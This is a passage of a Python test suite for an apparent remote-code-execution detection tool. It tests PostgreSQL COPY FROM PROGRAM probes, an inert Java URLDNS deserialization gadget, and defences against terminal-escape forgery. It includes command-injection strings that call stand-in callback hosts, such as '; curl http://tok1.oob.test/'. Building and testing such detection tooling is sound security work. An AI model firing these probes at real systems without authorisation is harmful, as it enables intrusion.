        names = [name for name, _ in intrusive._selected_bridges("unix")]
        self.assertIn("xxe_expect", names)
        self.assertNotIn("postgres_copy_program", names)

    def test_an_unknown_bridge_name_is_refused(self):
        method = ReflectedMath(self.gen, {"bridges": ("nope",), "max_safety": "stateful"})
        with self.assertRaises(ValueError) as caught:
            method._selected_bridges("unix")
        # Silently selecting nothing would make a run that rode no bridge read
        # exactly like one that rode them and came back clean.
        self.assertIn("nope", str(caught.exception))

    # -- probe shape ---------------------------------------------------------

    def test_the_bridge_probe_carries_the_command_and_no_separator(self):
        bridged = [p for p in self._probes() if p.carrier]
        self.assertTrue(bridged)
        for probe in bridged:
            self.assertIsNone(probe.separator,
                              "there is no running command inside COPY … FROM PROGRAM to break "
                              "out of, so the bare core is the probe")
            self.assertIn(probe.carrier, self.gen.bridges)

    def test_a_stateful_bridge_probe_names_the_object_it_created(self):
        bridged = [p for p in self._probes() if p.carrier == "postgres_copy_program"]
        self.assertTrue(bridged)
        for probe in bridged:
            table = re.search(r"CREATE TABLE (rk_\w+)", probe.payload)
            self.assertIsNotNone(table, probe.payload)
            self.assertEqual(probe.followup["cleanup"], f"DROP TABLE IF EXISTS {table.group(1)};")

    def test_the_timing_bridge_reuses_one_table_across_the_probe_pair(self):
        """Both halves of the 0s/Ns pair must address the same table.

        The screen fires the same bridge twice. A fresh table name per probe
        would litter, and — worse — without the leading DROP IF EXISTS the
        second CREATE fails, the statement aborts and the delay never happens,
        so a target that is executing reads as no delay at all."""
        probes = [p for p in self._probes(method=ParametricTime)
                  if p.separator and p.separator.startswith(ParametricTime.BRIDGE_PREFIX)]
        self.assertTrue(probes)
        postgres = [p for p in probes if p.separator.endswith("postgres_copy_program")]
        self.assertEqual(len(postgres), 2, "one probe at 0s and one at the base delay")
        tables = {re.search(r"CREATE TABLE (rk_\w+)", p.payload).group(1) for p in postgres}
        self.assertEqual(len(tables), 1, tables)
        for probe in postgres:
            self.assertIn("DROP TABLE IF EXISTS", probe.payload)

    def test_the_regression_rebuilds_the_bridge_it_screened(self):
        # The regression has to resend the exact shape the screen found, and a
        # bridge payload is built by a different path from a separator-led one.
        method = ParametricTime(self.gen, self.config)
        payload = method._payload(self.rec, 4.0, "bridge:postgres_copy_program", "unix")
        self.assertIn("COPY", payload)
        self.assertIn("sleep 4", payload)

    def test_the_oob_bridge_gives_each_bridge_its_own_token(self):
        config = dict(self.config, oob_host="oob.example", probe_depth="quick")
        bridged = [p for p in self._probes(method=rcekit.OobCallback, config=config) if p.carrier]
        self.assertTrue(bridged)
        # Sharing one token would mark every bridge confirmed as soon as any
        # single one of them called back.
        self.assertEqual(len({p.expected for p in bridged}), len(bridged))

    # -- end to end ----------------------------------------------------------

    def _pg_target(self, honour_program):
        """A "database" whose driver returns the last result set.

        `honour_program` decides whether COPY … FROM PROGRAM actually runs the
        program; when it does not, the endpoint still echoes the injected SQL,
        which is the reflection case a bridge must not confirm on."""
        import subprocess as _sub

        def route(method, path, params, headers, body):
            query = "SELECT * FROM t WHERE name='%s'" % params.get("name", "")
            program = re.search(r"COPY \w+ FROM PROGRAM '([^']*)'", query)
            if not honour_program or not program:
                return 200, query
            # POSIX_SHELL, not a hardcoded /bin/sh: that path does not exist on
            # Windows, the subprocess call fails, the fake database returns no
            # program output, and the bridge reports `negative` against a target
            # that ran the command. The same platform assumption the sinks in
            # this file already had.
            out = _sub.run([POSIX_SHELL, "-c", program.group(1)],
                           capture_output=True, text=True).stdout
            return 200, "rows:\n" + out

        return route

    def test_a_bridge_confirms_execution_through_the_query_language(self):
        with local_target(self._pg_target(True)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/s?name=FUZZ", methods=["reflected"],
                config={"bridges": ("postgres_copy_program",), "max_safety": "stateful"})
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, results)
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")
        self.assertIn("postgres_copy_program", confirmed[0]["detail"])
        self.assertIn("DROP TABLE IF EXISTS", confirmed[0]["cleanup"])

    def test_a_target_that_only_echoes_the_sql_does_not_confirm(self):
        # The endpoint returns the injected statement verbatim — including the
        # bridge — and executes nothing. The computed value is the difference.
        with local_target(self._pg_target(False)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/s?name=FUZZ", methods=["reflected"],
                config={"bridges": ("postgres_copy_program",), "max_safety": "stateful"})
        self.assertTrue(results)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class DeserializationSinkTestCase(unittest.TestCase):
    """`--methods deser`: proves an endpoint deserializes, and stops there.

    The verdict boundary is the whole deliverable. Deserialization RCE depends
    on gadgets in the target's classpath, which RCEKit cannot see, so this
    method must never say `executed` — that word is reserved for execution and
    has to stay that way to mean anything. Its strongest outcome is its own
    verdict, `deserialization-sink`, which is a real proven finding about a
    different property."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="java", context="raw")

    def _probes(self, config=None):
        import random as _random
        return rcekit.DeserSink(self.gen, config or {}).build_probes(
            self.rec, _random.Random(5))

    # -- the verdict boundary ------------------------------------------------

    def test_the_method_can_never_report_confirmed(self):
        self.assertEqual(rcekit.DeserSink.tier, "deserialization-sink")
        source = inspect.getsource(rcekit.DeserSink)
        self.assertNotIn('Verdict("executed"', source,
                         "reaching RCE from a deserialization sink depends on classpath "
                         "gadgets RCEKit cannot see; `executed` is for execution")

    def test_the_new_tier_sits_below_execution_and_above_a_guess(self):
        # A proven non-RCE finding must not outrank execution in triage, and
        # must not be lost behind a plain negative either.
        self.assertEqual(rcekit.overall_detection_verdict(
            [{"verdict": "deserialization-sink"}, {"verdict": "executed"}]), "executed")
        self.assertEqual(rcekit.overall_detection_verdict(
            [{"verdict": "deserialization-sink"}, {"verdict": "negative"}]),
            "deserialization-sink")
        # It used to sit below `needs-review` as well, on the argument that a
        # suspected RCE outranks a proven non-RCE. That held while `time`,
        # `boolean` and `write`'s uninterpreted file all reported there. Since
        # 3.0.0 each has its own tier and the only thing left under
        # `needs-review` is this method's own shape fingerprint -- a suspected
        # *deserialization*. Ranking that above `deserialization-sink` put a
        # guess above the proof of the same thing.
        self.assertEqual(rcekit.overall_detection_verdict(
            [{"verdict": "deserialization-sink"}, {"verdict": "needs-review"}]),
            "deserialization-sink")

    def test_a_dns_hit_reports_a_sink_and_says_it_is_not_rce(self):
        class FakeListener:
            hits = [{"token": "rkaaaaaaaaaa", "proto": "dns"}]
            tokens = {}

        method = rcekit.DeserSink(self.gen, {"oob_listener": FakeListener(), "oob_wait": 0})
        probe = Probe(payload="x", expected="rkaaaaaaaaaa", carrier="java", phase="dns")
        (_probe, verdict), = method._dns_verdicts([(probe, Observation(status=200, body=""))])
        self.assertEqual(verdict.status, "deserialization-sink")
        self.assertIn("NOT proof of RCE", verdict.evidence)

    # -- the Java gadget -----------------------------------------------------

    def test_the_java_gadget_is_a_valid_stream_carrying_the_callback_host(self):
        raw = rcekit.DeserSink.java_urldns("rktoken1.oob.example")
        self.assertTrue(raw.startswith(b"\xac\xed\x00\x05"), "java serialization magic")
        self.assertIn(b"java.util.HashMap", raw)
        self.assertIn(b"java.net.URL", raw)
        # Length-prefixed, which is why this is built in Python rather than
        # declared in the corpus as a static string.
        host = b"rktoken1.oob.example"
        self.assertIn(b"\x74" + struct.pack(">H", len(host)) + host, raw)

    def test_the_gadget_references_no_class_that_could_run(self):
        # Non-executing by construction: the callback proves the object graph
        # was reconstructed and nothing more. A gadget class in here would make
        # the method's own claim untrue.
        raw = rcekit.DeserSink.java_urldns("rk.oob.example")
        classes = re.findall(rb"(?:java|javax|org|com|sun)[\w.]+", raw)
        self.assertEqual(sorted({c.decode() for c in classes}),
                         ["java.net.URL", "java.util.HashMap"])

    def test_the_hash_code_is_written_uncomputed(self):
        # A cached hashCode means HashMap.readObject never asks the URL for one,
        # so the name is never resolved and the probe is inert.
        raw = rcekit.DeserSink.java_urldns("rk.oob.example")
        marker = raw.index(b"\x78\x70", raw.index(b"java.net.URL"))
        self.assertEqual(raw[marker + 2:marker + 6], b"\xff\xff\xff\xff")

    # -- probe construction --------------------------------------------------

    def test_an_address_for_the_callback_host_builds_no_gadget(self):
        """A gadget carries its token as a DNS label and has nowhere else.

        Given `10.0.0.9` the callback host was `<token>.10.0.0.9`, a name that
        resolves nowhere -- so the gadget went to the target as a real request
        from which no callback could follow by construction. `lookup` already
        refused an address for this reason; this method had no such test."""
        probes = self._probes({"oob_host": "10.0.0.9"})
        self.assertFalse([p for p in probes if p.phase == "dns"],
                         "a gadget was built for a host that cannot resolve")
        # The shape oracle needs no listener, so it is untouched: the method
        # still reports, it just cannot reach its own tier.
        self.assertTrue([p for p in probes if p.phase.startswith("shape/")])
        self.assertEqual(len(probes), len(self._probes()))

    def test_a_delegated_name_still_builds_the_gadget(self):
        # The guard against over-correcting the above: the skip is about an
        # address, and a name must still get the probe that reaches the tier.
        probes = self._probes({"oob_host": "oob.example.test"})
        dns = [p for p in probes if p.phase == "dns"]
        self.assertTrue(dns, "a delegated name lost the gadget it depends on")
        for probe in dns:
            self.assertTrue(probe.expected, "a gadget probe carries a token")

    def test_each_ecosystem_gets_every_shape_form_in_bracketing_order(self):
        # The order is part of the oracle, not presentation. The differential is
        # read across requests, so anything changing with the request index
        # rather than with the payload lands on whichever form goes last -- and
        # noise went last, every time, which is what made a throttling endpoint
        # look like a parser. The two noise probes now bracket the structured
        # pair, and they carry different payloads because the engine
        # de-duplicates by payload and would send an identical repeat once.
        probes = self._probes()
        for name in self.gen.deser_probes:
            shape = [p for p in probes
                     if p.carrier == name and p.phase.startswith("shape/")]
            with self.subTest(ecosystem=name):
                self.assertEqual(
                    [p.phase for p in shape],
                    ["shape/noise", "shape/wellformed",
                     "shape/truncated", "shape/noise_again"])
                self.assertEqual(
                    shape[0].payload, shape[-1].payload,
                    "the bracketing probes must be the same probe, byte for byte: "
                    "the differential asks whether the endpoint answered it alike")
                self.assertEqual(
                    len(shape[0].payload),
                    len(self.gen.deser_probes[name]["wellformed"]),
                    "the noise control must match the well-formed length, or a "
                    "size limit alone separates them")

    def test_the_noise_form_keeps_the_magic_and_matches_the_length(self):
        # Same magic, same length, random tail: an endpoint that merely stores
        # the value cannot tell it from the real thing, while a parser rejects
        # it where it rejects the truncated form.
        probes = {p.phase: p.payload for p in self._probes() if p.carrier == "php"}
        spec = self.gen.deser_probes["php"]
        self.assertTrue(probes["shape/noise"].startswith(spec["magic"]))
        self.assertEqual(len(probes["shape/noise"]), len(spec["wellformed"]))
        self.assertNotEqual(probes["shape/noise"], probes["shape/wellformed"])

    def test_the_dns_probe_is_only_built_when_a_callback_host_is_known(self):
        self.assertFalse([p for p in self._probes() if p.phase == "dns"])
        with_host = self._probes({"oob_host": "oob.example"})
        dns = [p for p in with_host if p.phase == "dns"]
        self.assertTrue(dns)
        # A token per ecosystem: sharing one would mark every format confirmed
        # as soon as any single one called back.
        self.assertEqual(len({p.expected for p in dns}), len(dns))
        for probe in dns:
            self.assertIn(probe.expected, probe.payload if probe.carrier != "java"
                          else base64.b64decode(probe.payload).decode("latin-1"))

    def test_it_declines_the_break_out_contexts(self):
        # The payload is a serialized object graph, so there is no surrounding
        # command or query to break out of.
        method = rcekit.DeserSink(self.gen, {})
        for context in ("sql", "javascript", "shell_single_quoted"):
            with self.subTest(context=context):
                self.assertFalse(method.applicable(make_record(context=context)))
        for context in ("raw", "json", "xml"):
            with self.subTest(context=context):
                self.assertTrue(method.applicable(make_record(context=context)))

    def test_an_unknown_format_name_is_refused(self):
        method = rcekit.DeserSink(self.gen, {"deser_formats": ("kotlin",)})
        with self.assertRaises(ValueError) as caught:
            method._ecosystems()
        self.assertIn("kotlin", str(caught.exception))

    # -- the shape differential ----------------------------------------------

    def _shape_target(self, parses):
        """An endpoint that either parses Java object streams or stores the value."""
        def route(method, path, params, headers, body):
            value = params.get("o", "")
            if not parses:
                return 200, "saved"
            try:
                raw = base64.b64decode(value, validate=True)
            except Exception:
                return 400, "bad base64"
            if not raw.startswith(b"\xac\xed\x00\x05"):
                return 400, "not a serialization stream"
            # Read the stream the way a parser does instead of sniffing one
            # byte. The `noise` form is the format's magic followed by random
            # characters, so `raw[4:5] not in (b"t", b"s")` let one through as
            # a well-formed object about once in 500 runs. All three forms then
            # answered alike, the differential correctly reported `negative`,
            # and this test -- which wants `needs-review` -- failed for a
            # reason that had nothing to do with the code under test.
            #
            # TC_STRING is what the corpus ships: 0x74, a two-byte big-endian
            # length, then exactly that many bytes. `wellformed` satisfies it,
            # `truncated` declares four bytes and supplies none, and noise
            # would have to guess its own length to get through.
            stream = raw[4:]
            if stream[0:1] != b"t" or len(stream) < 3:
                return 500, "StreamCorruptedException"
            if len(stream) - 3 != int.from_bytes(stream[1:3], "big"):
                return 500, "StreamCorruptedException"
            return 200, "object accepted"
        return route

    def test_a_parsing_endpoint_fingerprints_as_needs_review_only(self):
        with local_target(self._shape_target(True)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/api?o=FUZZ", methods=["deser"])
        java = [r for r in results if "java:" in r["detail"]]
        self.assertEqual([r["verdict"] for r in java], ["needs-review"])
        self.assertIn("NOT proof", java[0]["detail"])
        # A fingerprint is never promoted, however suggestive.
        self.assertFalse([r for r in results if r["verdict"] == "executed"])

    def test_an_endpoint_that_only_stores_the_value_is_negative(self):
        with local_target(self._shape_target(False)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/api?o=FUZZ", methods=["deser"])
        self.assertTrue(results)
        self.assertEqual({r["verdict"] for r in results}, {"negative"})

    def test_a_volatile_page_does_not_look_like_a_parser(self):
        # Request ids and timestamps differ between two identical error pages;
        # comparing raw bodies would make every endpoint fingerprint as one.
        counter = {"n": 0}

        def route(method, path, params, headers, body):
            counter["n"] += 1
            return 200, f"<p>request 8f3a91c4e5b7d206 at 1755{counter['n']:06d}</p>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/api?o=FUZZ", methods=["deser"])
        self.assertEqual({r["verdict"] for r in results}, {"negative"})


if __name__ == "__main__":
    unittest.main()


class TruncatedErrorResponseTestCase(unittest.TestCase):
    """A target may cut its own error response short. Reading that body raises
    *inside* the ``except HTTPError`` handler, where the sibling ``except
    Exception`` cannot catch it -- so before the guard, one malformed error
    response ended the whole run and lost every probe already fired."""

    def _serve(self, handler):
        import socket
        import threading
        server = socket.socket()
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("127.0.0.1", 0))
        server.listen(8)
        port = server.getsockname()[1]

        def drain_then_handle(conn):
            # Read the request before answering. A socket closed while inbound
            # data is still unread is reset rather than shut down gracefully --
            # on Windows that RST discards the send buffer, so the response this
            # fixture just wrote never reaches the client and the test sees a
            # connection error instead of the 500 it staged. Measured: the same
            # handler confirms 500 when it drains and reports WinError 10053
            # when it does not.
            conn.settimeout(5)
            try:
                conn.recv(65536)
            except OSError:
                pass
            handler(conn)

        def loop():
            while True:
                try:
                    conn, _ = server.accept()
                except OSError:
                    return
                threading.Thread(target=drain_then_handle, args=(conn,), daemon=True).start()

        threading.Thread(target=loop, daemon=True).start()
        self.addCleanup(server.close)
        return port

    def test_error_body_that_never_arrives_does_not_end_the_run(self):
        def truncate(conn):
            # Promise 4000 bytes, send 10, then reset the connection.
            conn.sendall(b"HTTP/1.1 500 Internal Server Error\r\n"
                         b"Content-Length: 4000\r\n\r\n" + b"A" * 10)
            conn.close()

        port = self._serve(truncate)
        generator = RCEKit()
        status, body, channels, elapsed = generator._fire_channels(
            "probe", f"http://127.0.0.1:{port}/x?cmd=FUZZ", "GET", None, None,
            "query_value", "json_string", 5)
        # Exactly what the guard promises: the status survives, and the body it
        # could not finish reading comes back empty rather than as a traceback.
        #
        # This used to accept `None` as well, which is what a *failed delivery*
        # looks like -- so it stayed green for years on a fixture that never
        # delivered the response at all (see _serve). A test that admits the
        # broken outcome alongside the correct one cannot tell them apart, and
        # this project treats that as the failure it is everywhere else.
        self.assertEqual(status, 500)
        self.assertEqual(body, "")
        self.assertIsInstance(channels, list)
        self.assertGreaterEqual(elapsed, 0.0)

    def test_readable_error_body_is_still_returned(self):
        """The guard must not cost the 500-stack-trace confirmations it exists
        alongside: a complete error body still comes back in full."""
        def complete(conn):
            body = b"computed 1355862 here"
            conn.sendall(b"HTTP/1.1 500 Internal Server Error\r\n"
                         b"Content-Length: %d\r\n\r\n" % len(body) + body)
            conn.close()

        port = self._serve(complete)
        generator = RCEKit()
        status, body, _, _ = generator._fire_channels(
            "probe", f"http://127.0.0.1:{port}/x?cmd=FUZZ", "GET", None, None,
            "query_value", "json_string", 5)
        self.assertEqual(status, 500)
        self.assertIn("1355862", body)


class TargetProfileValidationTestCase(unittest.TestCase):
    """A profile is hand-edited, so a typo in one is ordinary. It must produce
    an operator-readable message, not a traceback thousands of payloads later."""

    def test_top_level_must_be_an_object(self):
        for value in ([], None, "hello", 42, True):
            with self.subTest(value=value):
                with self.assertRaises(ValueError) as caught:
                    rcekit.validate_target_profile(value)
                self.assertIn("must be a JSON object", str(caught.exception))

    def test_selector_fields_reject_non_string_values(self):
        for field in ("environments", "contexts", "categories", "encodings",
                      "sink_decodes"):
            with self.subTest(field=field):
                with self.assertRaises(ValueError) as caught:
                    rcekit.validate_target_profile({field: 5})
                self.assertIn(field, str(caught.exception))

    def test_selector_string_is_one_name_not_one_character_each(self):
        """``"unix"`` iterated as characters selected nothing at all, and the
        empty run that followed was reported as a success."""
        profile = rcekit.validate_target_profile({"environments": "unix"})
        self.assertEqual(profile["environments"], ["unix"])
        profile = rcekit.validate_target_profile({"contexts": "raw, html"})
        self.assertEqual(profile["contexts"], ["raw", "html"])

    def test_deny_chars_accepts_a_string_or_a_list(self):
        self.assertEqual(
            rcekit.validate_target_profile({"deny_chars": ";|&"})["deny_chars"], ";|&")
        self.assertEqual(
            rcekit.validate_target_profile({"deny_chars": [";", "|"]})["deny_chars"],
            [";", "|"])
        for bad in (123, True, {"a": 1}):
            with self.subTest(bad=bad):
                with self.assertRaises(ValueError):
                    rcekit.validate_target_profile({"deny_chars": bad})

    def test_max_length_must_be_a_whole_number(self):
        self.assertEqual(
            rcekit.validate_target_profile({"max_length": 120})["max_length"], 120)
        for bad in ("abc", [1], {}, True):
            with self.subTest(bad=bad):
                with self.assertRaises(ValueError) as caught:
                    rcekit.validate_target_profile({"max_length": bad})
                self.assertIn("max_length", str(caught.exception))

    def test_request_must_be_an_object(self):
        with self.assertRaises(ValueError) as caught:
            rcekit.validate_target_profile({"request": 5})
        self.assertIn("request", str(caught.exception))

    def test_shipped_profiles_all_validate(self):
        shipped = sorted((Path(__file__).resolve().parent.parent / "profiles").glob("*.json"))
        self.assertTrue(shipped, "no profiles shipped to validate")
        for path in shipped:
            with self.subTest(profile=path.name):
                with path.open(encoding="utf-8") as handle:
                    rcekit.validate_target_profile(json.load(handle))


class UnknownSelectorWarningTestCase(unittest.TestCase):
    """A selector matching nothing yields an empty run, and an empty run reads
    as 'this target has no payloads'. Unknown names have to be named."""

    def test_unknown_environment_is_named(self):
        generator = RCEKit()
        with self.assertLogs("rcekit", level="WARNING") as logs:
            list(generator.generate_payload_records(selected_environments=["linux"]))
        joined = "\n".join(logs.output)
        self.assertIn("Unknown environment: linux", joined)
        # The message has to carry the answer, not just the complaint.
        self.assertIn("unix", joined)

    def test_unknown_encoding_is_named(self):
        generator = RCEKit()
        with self.assertLogs("rcekit", level="WARNING") as logs:
            list(generator.generate_payload_records(selected_encodings=["nosuchenc"]))
        self.assertIn("Unknown encoding: nosuchenc", "\n".join(logs.output))

    def test_known_selectors_stay_quiet(self):
        generator = RCEKit()
        with self.assertLogs("rcekit", level="WARNING") as logs:
            logger_under_test = rcekit.logger
            logger_under_test.warning("sentinel")
            list(generator.generate_payload_records(
                selected_environments=["unix"], selected_encodings=["url_encode"]))
        self.assertEqual([line for line in logs.output if "Unknown" in line], [])

    def test_defaults_never_warn(self):
        """The default lists are the corpus's own; warning on them would make
        every ordinary run noisy."""
        generator = RCEKit()
        with self.assertLogs("rcekit", level="WARNING") as logs:
            rcekit.logger.warning("sentinel")
            list(generator.generate_payload_records(max_safety="safe"))
        self.assertEqual(
            [line for line in logs.output if "Unknown environment" in line], [])


class TerminalSafeOutputTestCase(unittest.TestCase):
    """A callback's host and path are chosen by the target. Printed raw, an ESC
    byte lets that target rewrite the operator's terminal -- hiding a real hit
    or forging one."""

    def test_control_bytes_are_escaped(self):
        self.assertEqual(rcekit.terminal_safe("a\x1b[31mb"), "a\\x1b[31mb")
        self.assertEqual(rcekit.terminal_safe("x\ry\nz"), "x\\x0dy\\x0az")
        self.assertEqual(rcekit.terminal_safe("nul\x00here"), "nul\\x00here")

    def test_printable_text_is_untouched(self):
        for text in ("plain.host.example", "/path?q=1", "; curl http://x/", "héllo"):
            with self.subTest(text=text):
                self.assertEqual(rcekit.terminal_safe(text), text)

    def test_non_bmp_and_separator_codepoints_are_escaped(self):
        # U+2028 LINE SEPARATOR is non-printable but above 0xFF.
        self.assertEqual(rcekit.terminal_safe("a b"), "a\\u2028b")

    def test_listener_never_prints_a_raw_escape(self):
        import contextlib
        import io
        listener = OOBListener()
        hostile = "evil\x1b[31mRED\x1b[0m\x1b[2K\rspoofed"
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            hit = listener.record("http", "10.0.0.5", hostile, "/cb")
        printed = buffer.getvalue()
        self.assertNotIn("\x1b", printed)
        self.assertNotIn("\r", printed)
        self.assertIn("\\x1b", printed)
        # The record itself stays faithful -- only the display is escaped.
        self.assertEqual(hit["host"], hostile)

    def test_manifest_payload_is_escaped_on_the_hit_line(self):
        tokens = {"tok1": {"payload": "; curl http://tok1.oob.test/\r\n",
                           "category": "oob", "context": "raw"}}
        listener = OOBListener(tokens=tokens)
        import contextlib
        import io
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            listener.record("dns", "10.0.0.5", "tok1.oob.test", "")
        printed = buffer.getvalue()
        self.assertNotIn("\r", printed)
        self.assertIn("\\x0d", printed)


class ReportRowEscapingTestCase(unittest.TestCase):
    """The report's own rows, held to what the `[HIT]` line above already is.

    `terminal_safe` was written for callback hosts and applied to the one line
    that prints them. The report rows got none of it, and one of their fields
    comes off the wire: when a probe never arrives the delivery error is the
    body, and `_fire_channels`' generic handler puts `str(exc)` there.
    `http.client.BadStatusLine` is not an `HTTPError`, so it lands in that
    handler carrying the server's raw status line -- which the target writes.

    That reached the terminal verbatim through the `[detect] ... NEVER REACHED
    THE TARGET` row. A target answering with an erase-line sequence and a
    forged `EXECUTED` row wiped the line saying nothing had arrived and
    printed a confirmation for a run that tested nothing. This tool's claim is
    that its output can be trusted, so that was the output being forged.

    Three tests rather than one, because each catches a different way the fix
    could come undone: the helper itself, the report that has to use it, and
    every other row that must not go back to interpolating a result directly.
    """

    # Every field of a result that reaches a report row.
    FIELDS = ("detail", "payload", "cleanup", "point")

    def test_the_helper_escapes_every_string_field(self):
        hostile = "\x1b[2K\r[detect] EXECUTED (1):"
        shown = rcekit.display_result(
            {"detail": hostile, "payload": "a\nb", "status": 500,
             "verdict": "error", "cleanup": None})
        self.assertNotIn("\x1b", shown["detail"])
        self.assertNotIn("\r", shown["detail"])
        self.assertIn("\\x1b", shown["detail"])
        self.assertIn("\\x0d", shown["detail"])
        # A newline is what split a finding row across two lines.
        self.assertEqual(shown["payload"], "a\\x0ab")
        # Non-strings pass through: the row interpolates them too, and a
        # caller reads `status` as a number.
        self.assertEqual(shown["status"], 500)
        self.assertIsNone(shown["cleanup"])

    def test_a_target_cannot_write_escapes_into_the_report(self):
        """End to end, in the shape the vulnerability actually had.

        A raw socket rather than `BaseHTTPRequestHandler`: the point is a
        reply that is not a valid status line at all, which is what puts
        `BadStatusLine` in front of the generic handler. Run as a subprocess
        in a temporary cwd so `configure_logging`'s `rcekit.log` is not
        written into the repository."""
        import socket
        import threading

        forged = b"\x1b[2K\r[detect] EXECUTED (1): forged\r\n\r\n"
        server = socket.socket()
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("127.0.0.1", 0))
        port = server.getsockname()[1]
        server.listen(8)
        stop = threading.Event()

        def serve():
            while not stop.is_set():
                try:
                    conn, _ = server.accept()
                except OSError:
                    return
                try:
                    conn.recv(65535)
                    conn.sendall(forged)
                except OSError:
                    pass
                finally:
                    conn.close()

        thread = threading.Thread(target=serve, daemon=True)
        thread.start()
        try:
            with tempfile.TemporaryDirectory() as tmp:
                result = subprocess.run(
                    [sys.executable, str(SCRIPT), "--acknowledge-consent",
                     "--verify-url",
                     "http://127.0.0.1:%d/vuln?cmd=FUZZ" % port,
                     "--methods", "reflected", "--max-payloads", "1",
                     "--environments", "unix", "--contexts", "raw"],
                    cwd=tmp, capture_output=True, text=True, timeout=180)
        finally:
            stop.set()
            server.close()
            thread.join(timeout=5)
        self.assertEqual(result.returncode, 0, result.stderr[-600:])
        self.assertIn("NEVER REACHED THE TARGET", result.stdout,
                      "the error row still prints, so the assertions below "
                      "are reading the line that carried the escapes")
        # `text=True` normalises line endings, so a CR left in here is one the
        # target put *inside* a line.
        self.assertNotIn("\x1b", result.stdout,
                         "a target's bytes reached the terminal as a live "
                         "escape sequence")
        self.assertNotIn("\r", result.stdout,
                         "a target's carriage return reached the terminal, "
                         "which rewrites the line the operator just read")
        self.assertIn("\\x1b", result.stdout,
                      "what arrived should still be visible, escaped, so the "
                      "operator can see that something tried this")

    def test_no_report_row_interpolates_a_result_directly(self):
        """The guard that holds without someone remembering it.

        Fifteen row sites across three reports, and the fix is a fix only
        while all fifteen go through `display_result` -- `detail` is the one
        left out last time. Read with `ast` rather than by grepping, and with
        a floor on what was found, so this cannot pass because the report
        moved somewhere the pattern no longer matches. That floor earned its
        keep immediately: on 3.8 the slice arrives wrapped and every access was
        skipped, so without it this passed on 3.8 while checking nothing.

        Scoped to f-strings inside `main`, which is what a report row is, and
        deliberately not to `print` calls: the EXECUTED row builds its ` at
        <point>` fragment into a local one statement above the `print`, so a
        check that only looked inside the call would have missed the field
        that names the injection point. Reads that never reach a row stay out
        for the same reason -- `--listen` tests `h["payload"]` for
        truthiness, which is not output."""
        tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        main = next((node for node in ast.walk(tree)
                     if isinstance(node, ast.FunctionDef) and node.name == "main"),
                    None)
        self.assertIsNotNone(main, "rcekit.py has no main() to read")
        offenders = []
        escaped_rows = 0
        for text in (node for node in ast.walk(main)
                     if isinstance(node, ast.JoinedStr)):
            for inner in ast.walk(text):
                if not isinstance(inner, ast.Subscript):
                    continue
                # 3.8 wraps a simple subscript index in `ast.Index`; 3.9
                # represents it by its value directly. Unwrapped by shape
                # rather than by naming `ast.Index`, which is deprecated and
                # due for removal while the matrix this has to pass runs 3.8
                # through 3.13 -- and which cannot be used to build the 3.8
                # shape on 3.9+ anyway, because its `__new__` returns the value
                # it was handed. A `Slice` carries no `value` and falls
                # through.
                key = inner.slice
                if not isinstance(key, ast.Constant):
                    key = getattr(key, "value", key)
                if not (isinstance(key, ast.Constant)
                        and key.value in self.FIELDS
                        and isinstance(inner.ctx, ast.Load)):
                    continue
                base = inner.value
                if isinstance(base, ast.Name) and base.id == "shown":
                    escaped_rows += 1
                elif (isinstance(base, ast.Call)
                      and isinstance(base.func, ast.Name)
                      and base.func.id == "display_result"):
                    escaped_rows += 1
                else:
                    offenders.append((inner.lineno, key.value))
        self.assertEqual(
            sorted(set(offenders)), [],
            "rcekit.py builds a report row from a result field without "
            "passing it through display_result, at %s. A field that has been "
            "off the wire reaches the operator's terminal raw there."
            % sorted(set(offenders)))
        self.assertGreaterEqual(
            escaped_rows, 10,
            "fewer escaped row fields than the report has rows; this check is "
            "no longer reading the report")


class ResponseShapeTestCase(unittest.TestCase):
    """The signature the boolean oracle reads.

    A boolean channel carries one bit, read from whether the response changed.
    So everything this function is blind to is a way the oracle cannot be
    lied to, and everything it can see is the oracle's whole vocabulary.
    """

    PAGE = "<html><body><ul>{items}</ul>{tail}</body></html>"

    def _page(self, items, tail=""):
        return self.PAGE.format(
            items="".join(f"<li>{item}</li>" for item in items), tail=tail)

    def test_reflecting_two_different_payloads_leaves_one_shape(self):
        """The guard that keeps this oracle off a plain reflection target.

        It is structural rather than lucky: a reflected payload lands in the
        text between two tags, and the text between two tags is what the
        signature throws away. Measured against a reflect-only target, a
        length-based signature claimed a differential in 13 of 25 runs."""
        first = "<p>searched for: 1234*5678==7006652</p><ul><li>a</li></ul>"
        second = "<p>searched for: 4321*8765==1000000</p><ul><li>a</li></ul>"
        self.assertEqual(rcekit.response_shape(200, first),
                         rcekit.response_shape(200, second))

    def test_two_bodies_of_different_length_share_a_shape(self):
        # The direct statement of "not a length". Same structure, very
        # different size.
        self.assertEqual(rcekit.response_shape(200, self._page(["a"])),
                         rcekit.response_shape(200, self._page(["a" * 400])))

    def test_a_structural_difference_is_seen(self):
        # And the signal the oracle actually lives on: a predicate that
        # selected rows against one that selected none.
        self.assertNotEqual(rcekit.response_shape(200, self._page(["a", "b", "c"])),
                            rcekit.response_shape(200, self._page([])))

    def test_a_comment_carrying_a_counter_is_not_a_difference(self):
        self.assertEqual(
            rcekit.response_shape(200, self._page(["a"], "<!--rendered in 4ms-->")),
            rcekit.response_shape(200, self._page(["a"], "<!--rendered in 91ms-->")))

    def test_an_attribute_that_changes_every_request_is_not_a_difference(self):
        # A CSRF token or a request id makes every response unique. Comparing
        # raw bodies read `unstable` in 25 of 25 runs against a target that was
        # genuinely vulnerable -- the oracle could not be used at all.
        first = "<html><head><meta name=csrf content='ab12'></head><body><p>x</p></body></html>"
        second = "<html><head><meta name=csrf content='ff99'></head><body><p>x</p></body></html>"
